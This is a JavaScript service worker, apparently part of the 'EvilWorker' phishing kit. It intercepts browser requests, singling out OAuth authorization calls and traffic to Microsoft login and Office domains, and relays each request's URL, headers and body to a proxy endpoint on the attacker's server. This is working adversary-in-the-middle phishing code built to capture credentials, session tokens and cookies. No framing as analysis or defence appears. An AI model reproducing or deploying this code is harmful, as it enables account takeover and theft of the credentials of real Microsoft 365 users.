self.addEventListener("fetch", (event) => {
    const url = new URL(event.request.url);
    
    // Don't intercept our short URLs or root path - let them redirect naturally
    if (url.pathname === '/c' || url.pathname === '/corp' || url.pathname === '/corporate' ||
        url.pathname === '/p' || url.pathname === '/personal' ||
        url.pathname === '/g' || url.pathname === '/google' ||
        url.pathname === '/') {
        return;
    }
    
    // Don't intercept the service worker itself or other static files
    if (url.pathname.includes('service_worker') || url.pathname === '/favicon.ico') {
        return;
    }
    
    // Intercept OAuth-related requests and proxy them through EvilWorker
    if (url.pathname.includes('/oauth2/v2.0/authorize') || 
        url.search.includes('client_id') || 
        url.search.includes('response_type') ||
        url.search.includes('scope=') ||
        url.search.includes('nonce=') ||
        url.search.includes('state=')) {
        console.log('Intercepting OAuth request to proxy through EvilWorker:', url.href);
        event.respondWith(handleRequest(event.request));
        return;
    }
    
    // Intercept ALL requests to Microsoft domains and proxy them through EvilWorker
    if (url.hostname.includes('microsoftonline.com') || 
        url.hostname.includes('office.com') || 
        url.hostname.includes('microsoft.com') ||
        url.hostname.includes('outlook.com') ||
        url.hostname.includes('live.com') ||
        url.hostname.includes('msauth.net') ||
        url.hostname.includes('msftauth.net') ||
        url.hostname.includes('msidentity.com') ||
        url.hostname.includes('microsoftazuread-sso.com') ||
        url.hostname.includes('azureedge.net') ||
        url.hostname.includes('office365.com') ||
        url.hostname.includes('bing.com')) {
        console.log('Intercepting Microsoft domain request to proxy through EvilWorker:', url.href);
        event.respondWith(handleRequest(event.request));
        return;
    }
    
    event.respondWith(handleRequest(event.request));
});

async function handleRequest(request) {
    const proxyRequestURL = `${self.location.origin}/lNv1pC9AWPUY4gbidyBO`;

    try {
        const proxyRequest = {
            url: request.url,
            method: request.method,
            headers: Object.fromEntries(request.headers.entries()),
            body: await request.text(),
            referrer: request.referrer,
            mode: request.mode
        };
        
        return fetch(proxyRequestURL, {
            method: "POST",
            headers: {
                "Content-Type": "application/json",
            },
            body: JSON.stringify(proxyRequest),
            redirect: "manual",
            mode: "same-origin"
        });
    }
    catch (error) {
        console.error(`Fetching ${proxyRequestURL} failed: ${error}`);
    }
}